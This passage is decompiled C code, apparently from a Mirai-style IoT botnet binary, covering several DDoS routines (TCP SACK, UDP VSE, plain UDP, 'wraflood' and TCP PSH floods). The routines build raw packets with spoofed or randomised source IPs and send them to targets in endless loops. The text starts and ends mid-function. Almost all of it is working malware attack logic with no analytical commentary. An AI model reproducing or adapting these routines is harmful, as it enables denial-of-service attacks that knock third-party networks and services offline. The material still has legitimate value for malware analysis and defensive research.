    if (uVar7 == uVar1) {
      uVar4 = rand_next();
    }
    *(ushort *)param_2->sa_data = uVar4;
    __fd = socket(2,2,0);
    *(int *)((int)pvVar6 + iVar13 * 4) = __fd;
    if (__fd == -1) break;
    local_38.sa_family = 2;
    local_38.sa_data[2] = '\0';
    local_38.sa_data[3] = '\0';
    local_38.sa_data[4] = '\0';
    local_38.sa_data[5] = '\0';
    local_38.sa_data._0_2_ = uVar3;
    bind(__fd,&local_38,0x10);
    if ((byte)param_2[1].sa_data[2] < 0x20) {
      uVar11._0_2_ = param_2[1].sa_family;
      uVar11._2_1_ = param_2[1].sa_data[0];
      uVar11._3_1_ = param_2[1].sa_data[1];
      iVar10 = __bswapsi2(uVar11);
      uVar8 = rand_next();
      uVar11 = __bswapsi2(iVar10 + (uVar8 >> (uint)(byte)param_2[1].sa_data[2]));
      *(undefined4 *)(param_2->sa_data + 2) = uVar11;
    }
    connect(__fd,param_2,0x10);
    iVar13 = iVar13 + 1;
    param_2 = (sockaddr *)(param_2[1].sa_data + 6);
  }
  return;
}

// ---- attack_tcpsack @ 00012f88 ----

void attack_tcpsack(size_t param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  undefined1 uVar1;
  undefined1 uVar2;
  char cVar3;
  ushort uVar4;
  ushort uVar5;
  ushort uVar6;
  ushort uVar7;
  ushort uVar8;
  ushort uVar9;
  undefined2 uVar10;
  void *pvVar11;
  uint uVar12;
  uint uVar13;
  uint uVar14;
  uint uVar15;
  uint uVar16;
  int __fd;
  int iVar17;
  uint uVar18;
  undefined4 uVar19;
  undefined1 *puVar20;
  uint uVar21;
  sockaddr *__addr;
  void *__buf;
  int iVar22;
  int local_2c [2];
  
  pvVar11 = calloc(param_1,4);
  iVar22 = DAT_0001348c + 0x12fc0;
  uVar1 = attack_get_opt_int(param_3,param_4,2,0);
  uVar12 = attack_get_opt_int(param_3,param_4,3,DAT_00013490);
  uVar2 = attack_get_opt_int(param_3,param_4,4,0x40);
  cVar3 = attack_get_opt_int(param_3,param_4,5,1);
  uVar13 = attack_get_opt_int(param_3,param_4,6,DAT_00013490);
  uVar14 = attack_get_opt_int(param_3,param_4,7,DAT_00013490);
  uVar15 = attack_get_opt_int(param_3,param_4,0x11,DAT_00013490);
  uVar16 = attack_get_opt_int(param_3,param_4,0x12,0);
  uVar4 = attack_get_opt_int(param_3,param_4,0xb,0);
  uVar5 = attack_get_opt_int(param_3,param_4,0xc,0);
  uVar6 = attack_get_opt_int(param_3,param_4,0xd,0);
  uVar7 = attack_get_opt_int(param_3,param_4,0xe,0);
  uVar8 = attack_get_opt_int(param_3,param_4,0xf,0);
  uVar9 = attack_get_opt_int(param_3,param_4,0x10,0);
  iVar22 = attack_get_opt_ip(param_3,param_4,0x19,**(undefined4 **)(iVar22 + DAT_00013494));
  __fd = socket(2,3,6);
  if (__fd != -1) {
    local_2c[0] = 1;
    iVar17 = setsockopt(__fd,0,3,local_2c,4);
    if (iVar17 != -1) {
      uVar13 = uVar13 & 0xffff;
      uVar14 = uVar14 & 0xffff;
      local_2c[0] = 0;
      while (uVar21 = DAT_00013490, local_2c[0] < (int)param_1) {
        rand();
        iVar17 = local_2c[0];
        puVar20 = (undefined1 *)calloc(DAT_00013490,1);
        *(undefined1 **)((int)pvVar11 + iVar17 * 4) = puVar20;
        *puVar20 = 0x45;
        *(undefined2 *)(puVar20 + 2) = 0x3c00;
        if (cVar3 != '\0') {
          *(undefined2 *)(puVar20 + 6) = 0x40;
        }
        puVar20[9] = 6;
        *(int *)(puVar20 + 0xc) = iVar22;
        puVar20[1] = uVar1;
        *(undefined4 *)(puVar20 + 0x10) = *(undefined4 *)(iVar17 * 0x18 + param_2 + 0x10);
        *(ushort *)(puVar20 + 0x14) = (ushort)(uVar13 >> 8) | (ushort)(uVar13 << 8);
        *(ushort *)(puVar20 + 0x16) = (ushort)(uVar14 >> 8) | (ushort)(uVar14 << 8);
        *(ushort *)(puVar20 + 4) = (ushort)(byte)(uVar12 >> 8) | (ushort)((uVar12 << 0x10) >> 8);
        puVar20[8] = uVar2;
        *(uint *)(puVar20 + 0x18) = (uVar15 << 0x10) >> 0x18 | (uVar15 & 0xff) << 8;
        *(ushort *)(puVar20 + 0x20) =
             (uVar9 & 1) << 8 | 0xa0 | (uVar8 & 1) << 9 | (uVar7 & 1) << 10 | (uVar6 & 1) << 0xb |
             (uVar5 & 1) << 0xc | (uVar4 & 1) << 0xd | *(ushort *)(puVar20 + 0x20) & 0xc00f;
        *(short *)(puVar20 + 0x28) = (short)DAT_00013498;
        uVar21 = rand_next();
        iVar17 = (uVar21 & 0xf) + 0x578;
        *(ushort *)(puVar20 + 0x2a) = (ushort)((uint)iVar17 >> 8) | (short)iVar17 * 0x100;
        *(undefined4 *)(puVar20 + 0x2c) = DAT_0001349c;
        uVar19 = rand_next();
        *(undefined4 *)(puVar20 + 0x34) = 0;
        *(undefined4 *)(puVar20 + 0x38) = DAT_000134a0;
        local_2c[0] = local_2c[0] + 1;
        *(undefined4 *)(puVar20 + 0x30) = uVar19;
      }
      do {
        for (local_2c[0] = 0; local_2c[0] < (int)param_1; local_2c[0] = local_2c[0] + 1) {
          __buf = *(void **)((int)pvVar11 + local_2c[0] * 4);
          iVar17 = local_2c[0] * 0x18 + param_2;
          if (*(byte *)(iVar17 + 0x14) < 0x20) {
            iVar17 = __bswapsi2(*(undefined4 *)(iVar17 + 0x10));
            uVar18 = rand_next();
            uVar19 = __bswapsi2(iVar17 + (uVar18 >>
                                         (uint)*(byte *)(local_2c[0] * 0x18 + param_2 + 0x14)));
            *(undefined4 *)((int)__buf + 0x10) = uVar19;
          }
          if (iVar22 == -1) {
            uVar19 = rand_next();
            *(undefined4 *)((int)__buf + 0xc) = uVar19;
          }
          if ((uVar12 & 0xffff) == uVar21) {
            uVar10 = rand_next();
            *(undefined2 *)((int)__buf + 4) = uVar10;
          }
          if (uVar13 == uVar21) {
            uVar10 = rand_next();
            *(undefined2 *)((int)__buf + 0x14) = uVar10;
          }
          if (uVar14 == uVar21) {
            uVar10 = rand_next();
            *(undefined2 *)((int)__buf + 0x16) = uVar10;
          }
          if (uVar15 == uVar21) {
            uVar19 = rand_next();
            *(undefined4 *)((int)__buf + 0x18) = uVar19;
          }
          if (uVar16 == uVar21) {
            uVar19 = rand_next();
            *(undefined4 *)((int)__buf + 0x1c) = uVar19;
          }
          if ((uVar4 & 0xff) != 0) {
            uVar10 = rand_next();
            *(undefined2 *)((int)__buf + 0x26) = uVar10;
          }
          *(undefined2 *)((int)__buf + 10) = 0;
          uVar10 = checksum_generic(__buf,0x14);
          *(undefined2 *)((int)__buf + 0x24) = 0;
          *(undefined2 *)((int)__buf + 10) = uVar10;
          uVar10 = checksum_tcpudp(__buf,(int)__buf + 0x14,0x2800,0x28);
          __addr = (sockaddr *)(local_2c[0] * 0x18 + param_2);
          *(undefined2 *)__addr->sa_data = *(undefined2 *)((int)__buf + 0x16);
          *(undefined2 *)((int)__buf + 0x24) = uVar10;
          sendto(__fd,__buf,0x3c,0x4000,__addr,0x10);
        }
      } while( true );
    }
    close(__fd);
  }
  return;
}

// ---- attack_udp_vse @ 000134a4 ----

void attack_udp_vse(size_t param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  uint uVar1;
  undefined1 uVar2;
  undefined1 uVar3;
  char cVar4;
  undefined2 uVar5;
  void *pvVar6;
  uint uVar7;
  uint uVar8;
  uint uVar9;
  undefined4 uVar10;
  int __fd;
  int iVar11;
  uint uVar12;
  undefined1 *puVar13;
  sockaddr *__addr;
  void *__buf;
  int iVar14;
  int iVar15;
  int local_30;
  uint local_2c [2];
  
  pvVar6 = calloc(param_1,4);
  iVar14 = DAT_00013804 + 0x134dc;
  uVar2 = attack_get_opt_int(param_3,param_4,2,0);
  uVar7 = attack_get_opt_int(param_3,param_4,3,DAT_00013808);
  uVar3 = attack_get_opt_int(param_3,param_4,4,0x40);
  cVar4 = attack_get_opt_int(param_3,param_4,5,0);
  uVar8 = attack_get_opt_int(param_3,param_4,6,DAT_00013808);
  uVar9 = attack_get_opt_int(param_3,param_4,7,DAT_0001380c);
  table_unlock_val(2);
  uVar10 = table_retrieve_val(2,local_2c);
  __fd = socket(2,3,0x11);
  if (__fd != -1) {
    local_30 = 1;
    iVar11 = setsockopt(__fd,0,3,&local_30,4);
    if (iVar11 != -1) {
      uVar8 = uVar8 & 0xffff;
      uVar9 = uVar9 & 0xffff;
      iVar11 = 0;
      while (uVar1 = DAT_00013808, iVar11 < (int)param_1) {
        local_30 = iVar11;
        puVar13 = (undefined1 *)calloc(0x80,1);
        *(undefined1 **)((int)pvVar6 + iVar11 * 4) = puVar13;
        *puVar13 = 0x45;
        puVar13[1] = uVar2;
        iVar15 = (local_2c[0] & 0xffff) + 0x20;
        *(ushort *)(puVar13 + 2) =
             (ushort)(byte)((uint)(iVar15 * 0x10000) >> 0x18) | (short)iVar15 * 0x100;
        if (cVar4 != '\0') {
          *(undefined2 *)(puVar13 + 6) = 0x40;
        }
        puVar13[9] = 0x11;
        iVar15 = DAT_00013810;
        *(ushort *)(puVar13 + 4) = (ushort)(byte)(uVar7 >> 8) | (ushort)((uVar7 << 0x10) >> 8);
        puVar13[8] = uVar3;
        *(undefined4 *)(puVar13 + 0xc) = **(undefined4 **)(iVar14 + iVar15);
        iVar15 = (local_2c[0] & 0xffff) + 0xc;
        *(undefined4 *)(puVar13 + 0x10) = *(undefined4 *)(iVar11 * 0x18 + param_2 + 0x10);
        *(ushort *)(puVar13 + 0x14) = (ushort)(uVar8 >> 8) | (ushort)(uVar8 << 8);
        *(ushort *)(puVar13 + 0x16) = (ushort)(uVar9 >> 8) | (ushort)(uVar9 << 8);
        *(ushort *)(puVar13 + 0x18) =
             (ushort)(byte)((uint)(iVar15 * 0x10000) >> 0x18) | (short)iVar15 * 0x100;
        *(undefined4 *)(puVar13 + 0x1c) = 0xffffffff;
        util_memcpy(puVar13 + 0x20,uVar10);
        iVar11 = local_30 + 1;
      }
      do {
        for (local_30 = 0; local_30 < (int)param_1; local_30 = local_30 + 1) {
          __buf = *(void **)((int)pvVar6 + local_30 * 4);
          iVar14 = local_30 * 0x18 + param_2;
          if (*(byte *)(iVar14 + 0x14) < 0x20) {
            iVar14 = __bswapsi2(*(undefined4 *)(iVar14 + 0x10));
            uVar12 = rand_next();
            uVar10 = __bswapsi2(iVar14 + (uVar12 >>
                                         (uint)*(byte *)(local_30 * 0x18 + param_2 + 0x14)));
            *(undefined4 *)((int)__buf + 0x10) = uVar10;
          }
          if ((uVar7 & 0xffff) == uVar1) {
            uVar5 = rand_next();
            *(undefined2 *)((int)__buf + 4) = uVar5;
          }
          if (uVar8 == uVar1) {
            uVar5 = rand_next();
            *(undefined2 *)((int)__buf + 0x14) = uVar5;
          }
          if (uVar9 == uVar1) {
            uVar5 = rand_next();
            *(undefined2 *)((int)__buf + 0x16) = uVar5;
          }
          *(undefined2 *)((int)__buf + 10) = 0;
          uVar5 = checksum_generic(__buf,0x14);
          *(undefined2 *)((int)__buf + 0x1a) = 0;
          *(undefined2 *)((int)__buf + 10) = uVar5;
          uVar5 = checksum_tcpudp(__buf,(int)__buf + 0x14,*(undefined2 *)((int)__buf + 0x18),
                                  local_2c[0] + 0xc);
          __addr = (sockaddr *)(local_30 * 0x18 + param_2);
          *(undefined2 *)__addr->sa_data = *(undefined2 *)((int)__buf + 0x16);
          *(undefined2 *)((int)__buf + 0x1a) = uVar5;
          sendto(__fd,__buf,local_2c[0] + 0x20,0x4000,__addr,0x10);
        }
      } while( true );
    }
    close(__fd);
  }
  return;
}

// ---- attack_udp_plain @ 00013814 ----

void attack_udp_plain(size_t param_1,sockaddr *param_2,undefined4 param_3,undefined4 param_4)

{
  uint uVar1;
  char cVar2;
  ushort uVar3;
  ushort uVar4;
  void *pvVar5;
  void *pvVar6;
  uint uVar7;
  uint uVar8;
  uint uVar9;
  int __fd;
  int iVar10;
  undefined4 uVar11;
  size_t sVar12;
  int iVar13;
  void *pvVar14;
  sockaddr local_38;
  
  pvVar5 = calloc(param_1,4);
  uVar1 = DAT_00013a24;
  pvVar6 = calloc(param_1,4);
  uVar7 = attack_get_opt_int(param_3,param_4,7,uVar1);
  uVar8 = attack_get_opt_int(param_3,param_4,6,uVar1);
  uVar7 = uVar7 & 0xffff;
  uVar9 = attack_get_opt_int(param_3,param_4,0,0x1000);
  cVar2 = attack_get_opt_int(param_3,param_4,1);
  memset(&local_38,0,0x10);
  if ((uVar8 & 0xffff) == uVar1) {
    uVar3 = rand_next();
  }
  else {
    uVar3 = (ushort)(byte)(uVar8 >> 8) | (ushort)((uVar8 & 0xffff) << 8);
  }
  iVar13 = 0;
  while( true ) {
    if ((int)param_1 <= iVar13) {
      do {
        for (sVar12 = 0; param_1 != sVar12; sVar12 = sVar12 + 1) {
          pvVar14 = *(void **)((int)pvVar5 + sVar12 * 4);
          if (cVar2 != '\0') {
            rand_str(pvVar14,uVar9 & uVar1);
          }
          send(*(int *)((int)pvVar6 + sVar12 * 4),pvVar14,uVar9 & uVar1,0x4000);
        }
      } while( true );
    }
    pvVar14 = calloc(DAT_00013a24,1);
    *(void **)((int)pvVar5 + iVar13 * 4) = pvVar14;
    uVar4 = (ushort)(uVar7 >> 8) | (ushort)(uVar7 << 8);
    if (uVar7 == uVar1) {
      uVar4 = rand_next();
    }
    *(ushort *)param_2->sa_data = uVar4;
    __fd = socket(2,2,0x11);
    *(int *)((int)pvVar6 + iVar13 * 4) = __fd;
    if (__fd == -1) break;
    local_38.sa_family = 2;
    local_38.sa_data[2] = '\0';
    local_38.sa_data[3] = '\0';
    local_38.sa_data[4] = '\0';
    local_38.sa_data[5] = '\0';
    local_38.sa_data._0_2_ = uVar3;
    bind(__fd,&local_38,0x10);
    if ((byte)param_2[1].sa_data[2] < 0x20) {
      uVar11._0_2_ = param_2[1].sa_family;
      uVar11._2_1_ = param_2[1].sa_data[0];
      uVar11._3_1_ = param_2[1].sa_data[1];
      iVar10 = __bswapsi2(uVar11);
      uVar8 = rand_next();
      uVar11 = __bswapsi2(iVar10 + (uVar8 >> (uint)(byte)param_2[1].sa_data[2]));
      *(undefined4 *)(param_2->sa_data + 2) = uVar11;
    }
    connect(__fd,param_2,0x10);
    iVar13 = iVar13 + 1;
    param_2 = (sockaddr *)(param_2[1].sa_data + 6);
  }
  return;
}

// ---- attack_wraflood @ 00013a28 ----

void attack_wraflood(size_t param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  uint uVar1;
  undefined1 uVar2;
  char cVar3;
  byte bVar4;
  byte bVar5;
  byte bVar6;
  byte bVar7;
  byte bVar8;
  byte bVar9;
  undefined2 uVar10;
  void *pvVar11;
  uint uVar12;
  uint uVar13;
  uint uVar14;
  uint uVar15;
  uint uVar16;
  uint uVar17;
  int __fd;
  int iVar18;
  undefined4 uVar19;
  uint uVar20;
  uint uVar21;
  uint uVar22;
  undefined1 *puVar23;
  char extraout_r1;
  char extraout_r1_00;
  char extraout_r1_01;
  char extraout_r1_02;
  char extraout_r1_03;
  int extraout_r1_04;
  int extraout_r1_05;
  int extraout_r1_06;
  sockaddr *__addr;
  void *__buf;
  int iVar24;
  int local_98;
  undefined4 local_94;
  undefined4 uStack_90;
  undefined4 uStack_8c;
  undefined4 local_88;
  undefined4 local_84;
  undefined4 uStack_80;
  undefined4 local_78 [4];
  undefined4 local_68;
  undefined4 uStack_64;
  undefined4 uStack_60;
  undefined4 uStack_5c;
  undefined4 local_58;
  undefined4 local_54;
  undefined4 uStack_50;
  undefined4 uStack_4c;
  undefined4 uStack_48;
  undefined4 local_44;
  undefined4 uStack_40;
  undefined4 uStack_3c;
  undefined4 uStack_38;
  undefined4 local_34;
  undefined4 uStack_30;
  undefined4 uStack_2c;
  
  rand_init();
  pvVar11 = calloc(param_1,4);
  iVar24 = DAT_0001405c + 0x13a68;
  uVar2 = attack_get_opt_int(param_3,param_4,2,0);
  uVar12 = attack_get_opt_int(param_3,param_4,3,DAT_00014060);
  uVar13 = attack_get_opt_int(param_3,param_4,4,0x40);
  cVar3 = attack_get_opt_int(param_3,param_4,5,0);
  uVar14 = attack_get_opt_int(param_3,param_4,6,DAT_00014060);
  uVar15 = attack_get_opt_int(param_3,param_4,7,DAT_00014060);
  uVar16 = attack_get_opt_int(param_3,param_4,0x11,DAT_00014060);
  uVar17 = attack_get_opt_int(param_3,param_4,0x12,0);
  bVar4 = attack_get_opt_int(param_3,param_4,0xb,0);
  bVar5 = attack_get_opt_int(param_3,param_4,0xc,0);
  bVar6 = attack_get_opt_int(param_3,param_4,0xd,0);
  bVar7 = attack_get_opt_int(param_3,param_4,0xe,0);
  bVar8 = attack_get_opt_int(param_3,param_4,0xf,1);
  bVar9 = attack_get_opt_int(param_3,param_4,0x10,0);
  attack_get_opt_int(param_3,param_4,1,0);
  iVar24 = attack_get_opt_ip(param_3,param_4,0x19,**(undefined4 **)(iVar24 + DAT_00014064));
  __fd = socket(2,3,6);
  if (__fd != -1) {
    local_98 = 1;
    iVar18 = setsockopt(__fd,0,3,&local_98,4);
    if (iVar18 != -1) {
      uVar13 = uVar13 & 0xff;
      uVar14 = uVar14 & 0xffff;
      uVar15 = uVar15 & 0xffff;
      iVar18 = 0;
      while (uVar1 = DAT_00014060, iVar18 < (int)param_1) {
        local_98 = iVar18;
        puVar23 = (undefined1 *)calloc(DAT_00014068,1);
        *(undefined1 **)((int)pvVar11 + iVar18 * 4) = puVar23;
        *puVar23 = 0x45;
        puVar23[1] = uVar2;
        *(undefined2 *)(puVar23 + 2) = 0x4000;
        *(ushort *)(puVar23 + 4) = (ushort)(byte)(uVar12 >> 8) | (ushort)((uVar12 << 0x10) >> 8);
        *(undefined2 *)(puVar23 + 6) = 0x40;
        if (uVar13 == 0) {
          uVar19 = rand_next();
          __aeabi_uidivmod(uVar19,0x1f);
          uVar13 = extraout_r1_04 + 100U & 0xff;
        }
        if (cVar3 != '\0') {
          *(undefined2 *)(puVar23 + 6) = 0x40;
        }
        *(int *)(puVar23 + 0xc) = iVar24;
        iVar18 = DAT_0001406c;
        *(undefined4 *)(puVar23 + 0x10) = *(undefined4 *)(local_98 * 0x18 + param_2 + 0x10);
        *(ushort *)(puVar23 + 0x14) = (ushort)(uVar14 >> 8) | (ushort)(uVar14 << 8);
        *(ushort *)(puVar23 + 0x16) = (ushort)(uVar15 >> 8) | (ushort)(uVar15 << 8);
        *(uint *)(puVar23 + 0x18) = (uVar16 << 0x10) >> 0x18 | (uVar16 & 0xff) << 8;
        puVar23[8] = (char)uVar13;
        puVar23[9] = 6;
        puVar23[0x21] =
             bVar9 & 1 | (bVar8 & 1) << 1 | (bVar7 & 1) << 2 | (bVar6 & 1) << 3 | (bVar5 & 1) << 4 |
             (bVar4 & 1) << 5 | puVar23[0x21] & 0xc0;
        local_54 = *(undefined4 *)(iVar18 + 0x13f38);
        uStack_50 = *(undefined4 *)(iVar18 + 0x13f3c);
        uStack_4c = *(undefined4 *)(iVar18 + 0x13f40);
        uStack_48 = *(undefined4 *)(iVar18 + 0x13f44);
        local_44 = *(undefined4 *)(iVar18 + 0x13f48);
        uStack_40 = *(undefined4 *)(iVar18 + 0x13f4c);
        uStack_3c = *(undefined4 *)(iVar18 + 0x13f50);
        uStack_38 = *(undefined4 *)(iVar18 + 0x13f54);
        local_34 = *(undefined4 *)(iVar18 + 0x13f58);
        uStack_30 = *(undefined4 *)(iVar18 + 0x13f5c);
        uStack_2c = *(undefined4 *)(iVar18 + 0x13f60);
        memcpy(&local_94,(void *)(iVar18 + 0x13f64),0x19);
        local_78[0] = *(undefined4 *)(iVar18 + 0x13f80);
        local_78[1] = *(undefined4 *)(iVar18 + 0x13f84);
        local_78[2] = *(undefined4 *)(iVar18 + 0x13f88);
        local_78[3] = *(undefined4 *)(iVar18 + 0x13f8c);
        local_68 = *(undefined4 *)(iVar18 + 0x13f90);
        uStack_64 = *(undefined4 *)(iVar18 + 0x13f94);
        uStack_60 = *(undefined4 *)(iVar18 + 0x13f98);
        uStack_5c = *(undefined4 *)(iVar18 + 0x13f9c);
        local_58 = *(undefined4 *)(iVar18 + 0x13fa0);
        uVar19 = rand_next();
        __aeabi_uidivmod(uVar19,9);
        local_94 = CONCAT13((char)local_78[extraout_r1_05],(undefined3)local_94);
        uVar19 = rand_next();
        __aeabi_uidivmod(uVar19,6);
        uStack_90 = CONCAT13(extraout_r1 + '\x06',(undefined3)uStack_90);
        uVar19 = rand_next();
        __aeabi_uidivmod(uVar19,0xfa);
        local_88 = CONCAT31(local_88._1_3_,extraout_r1_00 + '\x01');
        uVar19 = rand_next();
        __aeabi_uidivmod(uVar19,0xfa);
        local_88._0_2_ = CONCAT11(extraout_r1_01 + '\x01',(undefined1)local_88);
        uVar19 = rand_next();
        __aeabi_uidivmod(uVar19,0xfa);
        local_88._0_3_ = CONCAT12(extraout_r1_02 + '\x01',(undefined2)local_88);
        uVar19 = rand_next();
        __aeabi_uidivmod(uVar19,0xfa);
        local_88 = CONCAT13(extraout_r1_03 + '\x01',(undefined3)local_88);
        uVar19 = rand_next();
        __aeabi_uidivmod(uVar19,0xb);
        *(ushort *)(puVar23 + 0x22) =
             (ushort)*(byte *)((int)&local_54 + extraout_r1_06 * 4 + 1) |
             (ushort)((&local_54)[extraout_r1_06] << 8);
        *(undefined4 *)(puVar23 + 0x28) = local_94;
        *(undefined4 *)(puVar23 + 0x2c) = uStack_90;
        *(undefined4 *)(puVar23 + 0x30) = uStack_8c;
        *(undefined4 *)(puVar23 + 0x34) = local_88;
        *(undefined4 *)(puVar23 + 0x38) = local_84;
        *(undefined4 *)(puVar23 + 0x3c) = uStack_80;
        iVar18 = local_98 + 1;
        puVar23[0x20] = puVar23[0x20] & 0xbf | 0xb0;
      }
      do {
        for (local_98 = 0; local_98 < (int)param_1; local_98 = local_98 + 1) {
          __buf = *(void **)((int)pvVar11 + local_98 * 4);
          iVar18 = local_98 * 0x18 + param_2;
          if (*(byte *)(iVar18 + 0x14) < 0x20) {
            iVar18 = __bswapsi2(*(undefined4 *)(iVar18 + 0x10));
            uVar13 = rand_next();
            uVar19 = __bswapsi2(iVar18 + (uVar13 >>
                                         (uint)*(byte *)(local_98 * 0x18 + param_2 + 0x14)));
            *(undefined4 *)((int)__buf + 0x10) = uVar19;
          }
          if (iVar24 == -1) {
            uVar13 = rand_next();
            uVar20 = rand_next();
            uVar21 = rand_next();
            uVar22 = rand_next();
            *(uint *)((int)__buf + 0xc) =
                 uVar22 & 0xff | uVar21 & 0xff00 | uVar13 & 0xff000000 | uVar20 & 0xff0000;
          }
          if ((uVar12 & 0xffff) == uVar1) {
            uVar10 = rand_next();
            *(undefined2 *)((int)__buf + 4) = uVar10;
          }
          if (uVar14 == uVar1) {
            uVar10 = rand_next();
            *(undefined2 *)((int)__buf + 0x14) = uVar10;
          }
          if (uVar15 == uVar1) {
            uVar10 = rand_next();
            *(undefined2 *)((int)__buf + 0x16) = uVar10;
          }
          if (uVar16 == uVar1) {
            uVar19 = rand_next();
            *(undefined4 *)((int)__buf + 0x18) = uVar19;
          }
          if (uVar17 == uVar1) {
            uVar19 = rand_next();
            *(undefined4 *)((int)__buf + 0x1c) = uVar19;
          }
          *(undefined2 *)((int)__buf + 10) = 0;
          uVar10 = checksum_generic(__buf,0x14);
          *(undefined2 *)((int)__buf + 0x24) = 0;
          *(undefined2 *)((int)__buf + 10) = uVar10;
          uVar10 = checksum_tcpudp(__buf,(int)__buf + 0x14,0x2c00,0x2c);
          __addr = (sockaddr *)(local_98 * 0x18 + param_2);
          *(undefined2 *)__addr->sa_data = *(undefined2 *)((int)__buf + 0x16);
          *(undefined2 *)((int)__buf + 0x24) = uVar10;
          sendto(__fd,__buf,0x40,0x4000,__addr,0x10);
        }
      } while( true );
    }
    close(__fd);
  }
  return;
}

// ---- attack_tcppsh @ 00014070 ----

void attack_tcppsh(size_t param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  uint uVar1;
  undefined1 uVar2;
  undefined1 uVar3;
  char cVar4;
  char cVar5;
  ushort uVar6;
  ushort uVar7;
  ushort uVar8;
  ushort uVar9;
  ushort uVar10;
  ushort uVar11;
  undefined2 uVar12;
  void *pvVar13;
  uint uVar14;
  uint uVar15;
  uint uVar16;
  uint uVar17;
  uint uVar18;
  int iVar19;
  int __fd;
  int iVar20;
  uint uVar21;
  undefined4 uVar22;
  undefined1 *puVar23;
  long lVar24;
  undefined2 extraout_r1;
  sockaddr *__addr;
  void *__buf;
  int iVar25;
  int local_2c [2];
  
  pvVar13 = calloc(param_1,4);
  iVar25 = DAT_00014594 + 0x140a8;
  uVar2 = attack_get_opt_int(param_3,param_4,2,0);
  uVar14 = attack_get_opt_int(param_3,param_4,3,DAT_00014598);
  uVar3 = attack_get_opt_int(param_3,param_4,4,0x40);
  cVar4 = attack_get_opt_int(param_3,param_4,5,0);
  uVar15 = attack_get_opt_int(param_3,param_4,6,DAT_00014598);
  uVar16 = attack_get_opt_int(param_3,param_4,7,DAT_00014598);
  uVar17 = attack_get_opt_int(param_3,param_4,0x11,DAT_00014598);
  uVar18 = attack_get_opt_int(param_3,param_4,0x12,DAT_00014598);
  uVar6 = attack_get_opt_int(param_3,param_4,0xb,0);
  uVar7 = attack_get_opt_int(param_3,param_4,0xc,1);
  uVar8 = attack_get_opt_int(param_3,param_4,0xd,1);
  uVar9 = attack_get_opt_int(param_3,param_4,0xe,0);
  uVar10 = attack_get_opt_int(param_3,param_4,0xf,0);
  uVar11 = attack_get_opt_int(param_3,param_4,0x10,0);
  iVar19 = attack_get_opt_int(param_3,param_4,0,DAT_0001459c);
  cVar5 = attack_get_opt_int(param_3,param_4,1);
  iVar25 = attack_get_opt_ip(param_3,param_4,0x19,**(undefined4 **)(iVar25 + DAT_000145a0));
  __fd = socket(2,3,6);
  if (__fd != -1) {
    local_2c[0] = 1;
    iVar20 = setsockopt(__fd,0,3,local_2c,4);
    if (iVar20 != -1) {
      uVar14 = uVar14 & 0xffff;
      uVar15 = uVar15 & 0xffff;
      uVar16 = uVar16 & 0xffff;
      iVar20 = 0;
      while (uVar1 = DAT_00014598, iVar20 < (int)param_1) {
        local_2c[0] = iVar20;
        puVar23 = (undefined1 *)calloc(DAT_0001459c,1);
        *(undefined1 **)((int)pvVar13 + iVar20 * 4) = puVar23;
        *puVar23 = 0x45;
        *(ushort *)(puVar23 + 2) =
             (ushort)(byte)((uint)((iVar19 + 0x28) * 0x10000) >> 0x18) |
             (short)(iVar19 + 0x28) * 0x100;
        *(ushort *)(puVar23 + 4) = (ushort)(uVar14 >> 8) | (ushort)(uVar14 << 8);
        if (cVar4 != '\0') {
          *(undefined2 *)(puVar23 + 6) = 0x40;
        }
        puVar23[9] = 6;
        puVar23[1] = uVar2;
        puVar23[8] = uVar3;
        *(int *)(puVar23 + 0xc) = iVar25;
        *(undefined4 *)(puVar23 + 0x10) = *(undefined4 *)(iVar20 * 0x18 + param_2 + 0x10);
        *(ushort *)(puVar23 + 0x14) = (ushort)(uVar15 >> 8) | (ushort)(uVar15 << 8);
        *(ushort *)(puVar23 + 0x16) = (ushort)(uVar16 >> 8) | (ushort)(uVar16 << 8);
        *(uint *)(puVar23 + 0x18) = (uVar17 << 0x10) >> 0x18 | (uVar17 & 0xff) << 8;
        *(ushort *)(puVar23 + 0x20) =
             (uVar11 & 1) << 8 | 0xa0 | (uVar10 & 1) << 9 | (uVar9 & 1) << 10 | (uVar8 & 1) << 0xb |
             (uVar7 & 1) << 0xc | (uVar6 & 1) << 0xd | *(ushort *)(puVar23 + 0x20) & 0xc00f;
        lVar24 = rand();
        __aeabi_idivmod(lVar24,DAT_00014598);
        iVar20 = local_2c[0] + 1;
        *(undefined2 *)(puVar23 + 0x22) = extraout_r1;
      }
      do {
        for (local_2c[0] = 0; local_2c[0] < (int)param_1; local_2c[0] = local_2c[0] + 1) {
          __buf = *(void **)((int)pvVar13 + local_2c[0] * 4);
          iVar20 = local_2c[0] * 0x18 + param_2;
          if (*(byte *)(iVar20 + 0x14) < 0x20) {
            iVar20 = __bswapsi2(*(undefined4 *)(iVar20 + 0x10));
            uVar21 = rand_next();
            uVar22 = __bswapsi2(iVar20 + (uVar21 >>
                                         (uint)*(byte *)(local_2c[0] * 0x18 + param_2 + 0x14)));
            *(undefined4 *)((int)__buf + 0x10) = uVar22;
          }
          if (iVar25 == -1) {
            uVar22 = rand_next();
            *(undefined4 *)((int)__buf + 0xc) = uVar22;
          }
          if (uVar14 == uVar1) {
            uVar12 = rand_next();
            *(undefined2 *)((int)__buf + 4) = uVar12;
          }
          if (uVar15 == uVar1) {
            uVar12 = rand_next();
            *(undefined2 *)((int)__buf + 0x14) = uVar12;
          }
          if (uVar16 == uVar1) {
            uVar12 = rand_next();
            *(undefined2 *)((int)__buf + 0x16) = uVar12;
          }
          if (uVar17 == uVar1) {
            uVar22 = rand_next();
            *(undefined4 *)((int)__buf + 0x18) = uVar22;
          }
          if (uVar18 == uVar1) {
            uVar22 = rand_next();
            *(undefined4 *)((int)__buf + 0x1c) = uVar22;
          }
          if (cVar5 != '\0') {
            rand_str((int)__buf + 0x28,iVar19);
          }
          *(undefined2 *)((int)__buf + 10) = 0;
          uVar12 = checksum_generic(__buf,0x14);
          *(undefined2 *)((int)__buf + 0x24) = 0;
          *(undefined2 *)((int)__buf + 10) = uVar12;
          uVar12 = checksum_tcpudp(__buf,(int)__buf + 0x14,
                                   (uint)((iVar19 + 0x14) * 0x10000) >> 0x18 |
                                   (iVar19 + 0x14) * 0x100 & 0xffffU);
          __addr = (sockaddr *)(local_2c[0] * 0x18 + param_2);
          *(undefined2 *)__addr->sa_data = *(undefined2 *)((int)__buf + 0x16);
          *(undefined2 *)((int)__buf + 0x24) = uVar12;
